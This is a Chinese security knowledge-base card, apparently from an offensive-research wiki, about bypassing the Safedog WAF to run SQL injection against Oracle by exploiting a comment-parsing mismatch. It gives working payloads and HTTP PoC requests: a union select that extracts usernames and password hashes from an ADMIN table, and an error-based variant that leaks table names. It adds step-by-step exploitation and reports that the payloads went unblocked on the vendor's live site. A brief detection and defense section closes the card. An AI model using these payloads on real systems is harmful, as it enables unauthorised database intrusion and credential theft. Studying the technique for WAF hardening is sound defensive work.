---
id: web-generic-sqli-oracle-comment-context-mismatch-safedog-bypass
title: Oracle 注释上下文错位绕过安全狗：REGEXP_LIKE 字符串参数藏 /*、结尾 --*/ 收口，WAF 把 union 段当注释跳过而 Oracle 正常执行
type: scenario
domain: web
path: web/generic/sqli
technique: oracle-comment-context-mismatch-waf-bypass
tags:
- sqli
- oracle
- waf-bypass
- safedog
- comment
- parser-differential
- union
- error-based
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V879
  verified_at: '2026-11-16T22:37:35+08:00'
  notes: 已对照原文与全部8张图片核对：REGEXP_LIKE(null,'/*')...--*/ 与 --/*%0a 报错变体两条 payload、靶场回显 NF/哈希与 ORA-20000 DRG-11701 thesaurus ADMIN 均与截图一致；安全狗官网仅验证未被拦截（返回站点自身 ERROR 500），原文未在官网端到端取数，卡内已注明为本地靶场打通+官网放行；未复现。
url: /docs/web/generic/sqli/web-generic-sqli-oracle-comment-context-mismatch-safedog-bypass/
draft: false
kb_aliases:
- REGEXP_LIKE 绕安全狗
- Oracle 注释错位绕过 WAF
- /* ) union select ... --*/
- 字符串内 /* 绕过
- 安全狗注释剥离绕过
- Oracle 注释绕过狗
---

## 一句话结论

安全狗类 WAF 在字符串层面把 `/* … */` 之间的内容当注释整段跳过、不做关键字检查（把注入语句包进 `/*…*/` 即可放行，但 SQL 也会被注释掉无法执行）；利用 Oracle 注释语义的上下文差异可以两边讨好：把开注释的 `/*` 放进 SQL 字符串字面量（如 `REGEXP_LIKE(null, '/*')`，SQL 不视为注释），payload 以 `--*/` 结尾（SQL 里 `--` 是行注释、`*/` 被吞掉，WAF 里正好闭合它的注释段），于是 WAF 从不检查中间的 `union select … from ADMIN`，Oracle 却完整执行并回显数据。

## 原理

- **WAF 侧行为（原文实测前提）**：安全狗在 URL 解码后的字符串上做关键字正则匹配前，会对 `/* … */` 注释做剥离/跳过；被注释包裹的 `union select` 不会被拦截（原文把 `transferCode=4 /*union select …--*/` 发到安全狗防护的站点，未被拦截）。
- **只包注释的缺陷**：数字上下文中 `/*` 是真正的块注释起点，整条注入语句被注释掉，SQL 无法执行——这正是需要解决的矛盾。
- **union 变体的构造**：`and REGEXP_LIKE(null, '/*') union select null, to_nchar(UNAME), to_nchar(UPASS), null from ADMIN--*/`
  - 对 WAF：看到 `'/*')` 处出现 `/*`，把其后直到结尾 `*/` 的全部内容当作注释跳过，`union select … ADMIN` 不在检查范围内，放行。
  - 对 Oracle：`'/*'` 是 REGEXP_LIKE 的字符串参数，不是注释起点；`REGEXP_LIKE(null,'/*')` 求值为 NULL，配合 `ID=-1` 让原查询空集，`union select` 单独返回注入数据；结尾 `--*/` 中 `--` 开始行注释，把 `*/` 及原查询剩余部分全部注释掉。原文本地靶场回显 `NF` / `2a61f8bcfe7535eadcfa69eb4406ceb91970`。
  - `REGEXP_LIKE` 的作用只是提供一个「合法布尔函数调用 + 字符串实参」来携带 `/*`；任何能带 `'/*'` 字符串且语法合法的布尔表达式均可替代（此为推断）。
- **报错变体的构造**：`-1 --/*%0a and 1=ctxsys.drithsx.sn(1,(select table_name from user_tables where rownum=1))--*/`
  - 对 WAF：`/*` 之后整段（含报错函数）被当块注释跳过，放行。
  - 对 Oracle：`--/*` 是行注释，`%0a` 换行即结束行注释；随后 `and 1=ctxsys.drithsx.sn(1,(…))` 真正执行，抛 ORA-20000/DRG-11701，错误信息回显表名 `ADMIN`；结尾 `--*/` 再起行注释收口。原文本地靶场截图可见报错中的 `ADMIN`。
- **本质是解析器差异（parser differential）**：WAF 在字符串层面按 `/*`→`*/` 配对剥注释且不感知 SQL 字符串与行注释上下文；Oracle 按词法上下文区分字符串、块注释与行注释。两套解析器对同一段字节得出不同的「注释范围」，注入语句恰好落在两者差值里。
- **为什么需要 `%0a`（报错变体）**：Oracle 的 `--` 注释到行尾为止，必须用换行结束它才能让后面的条件执行；而 WAF 的块注释不因换行结束，仍一直跳过到 `*/`。

## 触发条件

- WAF 为安全狗类：在字符串层面剥离/跳过 `/*…*/` 注释后做关键字检查（原文在 www.safedog.cn 自身防护站点上验证未被拦截）。
- 后端为 Oracle，存在可注入 `and <表达式>` 的数字型/布尔上下文注入点。
- 目标不支持或未启用对「字符串字面量内 `/*`」「行注释内 `*/`」的语义化处理；`%0a`、`'`、`-` 未被过滤。
- union 变体需知道查询列数并用 `to_nchar()` 对齐字符串列类型；报错变体需 `ctxsys.drithsx.sn` 可用且详细 ORA 错误回显。
- 结尾的 `--` 之后必须没有换行（payload 末尾），否则 WAF 看到的注释段提前结束。

## 利用步骤

1. 验证 WAF 行为：把 `union select` 包进 `/* … */` 发出（如 `transferCode=4 /*union select null,to_nchar(user),null,null from dual--*/`），确认不被拦截；同时确认 SQL 未执行（整段被注释）。
2. 构造 union 错位 payload：`and REGEXP_LIKE(null, '/*') union select null, to_nchar(UNAME), to_nchar(UPASS), null from ADMIN--*/`，先在没有 WAF 的本地 Oracle 靶场验证语法与回显（原文回显 `NF`/哈希）。
3. 发到 WAF 防护目标：若返回站点自身错误页而非拦截提示，说明 WAF 已放行；按目标查询调整列数与类型（`to_nchar`）。
4. 报错通道变体：`-1 --/*%0a and 1=ctxsys.drithsx.sn(1,(select table_name from user_tables where rownum=1))--*/`，从 ORA-20000/DRG-11701 报错中读表名，再逐位取列名/数据。
5. 若 `REGEXP_LIKE` 被额外规则命中，换其他可携带 `'/*'` 的合法布尔表达式（推断可行）。

## PoC

```http
GET /?id=-1%20and%20REGEXP_LIKE(null,%20'/*')%20union%20select%20null,%20to_nchar(UNAME),%20to_nchar(UPASS),%20null%20from%20ADMIN--*/ HTTP/1.1
```

```http
GET /?id=-1%20--/*%0a%20and%201=ctxsys.drithsx.sn(1,(select%20table_name%20from%20user_tables%20where%20rownum=1))--*/ HTTP/1.1
```

说明：两条 payload 均在原文本地 Oracle 靶场执行成功（union 回显 `NF` 与密码哈希；报错回显 `ADMIN`），并在安全狗防护的官网站点上未被拦截（返回站点自身 500 错误页而非拦截页）；原文未在官网目标上完成端到端取数，实际环境可能不同，需按目标校准列数与函数。

## 变体与关联

- [[web-generic-sqli-safedog-comment-parser-differential-regexp]]：同类解析器差异绕过，MySQL 端用 `REGEXP "[x%23]"` 让 WAF 把 `#` 后内容当行注释丢弃；本卡是 Oracle 端用 `'/*'` 字符串参数 + `--*/` 收口伪造块注释段，机制不同。
- [[web-generic-sqli-oracle-numeric-literal-suffix-union-waf-bypass]]：同篇文章的数字字面量后缀粘连绕过，可与本卡组合。
- [[web-generic-sqli-oracle-safedog-whitespace-chr-chunked-bypass]]：同目标 WAF（安全狗）的空白字符/大小写/分块传输绕过，互补。
- 报错函数 `ctxsys.drithsx.sn` 的通用用法与检测见既有 Oracle 报错注入卡片。
- 边界：对字符串/注释做 SQL 词法解析的 WAF、对 `REGEXP_LIKE(…'/*')` 形态加专项规则的 WAF、以及对注释后内容仍做二次检查的实现会挡住；`--` 之后若有换行，WAF 注释段提前闭合，绕过失效。

## 检测与防御

- 检测：参数中出现 `REGEXP_LIKE(` 且实参含 `/*`、payload 尾部出现 `--*/` 或 `--%20*/`、`--/*` + `%0a` 组合、`ctxsys.drithsx.sn`/`utl_inaddr` 等 Oracle 高危函数名。
- 防御：WAF 先做 SQL 词法/语法分析，区分字符串字面量、块注释与行注释后再匹配关键字，不按字符串层面剥注释；对注释内容同样做关键字检查；处理 chunked/多重编码后的完整 payload。
- 应用侧：参数化查询/绑定变量；最小权限数据库账号；统一错误页并关闭详细 ORA 错误回显。
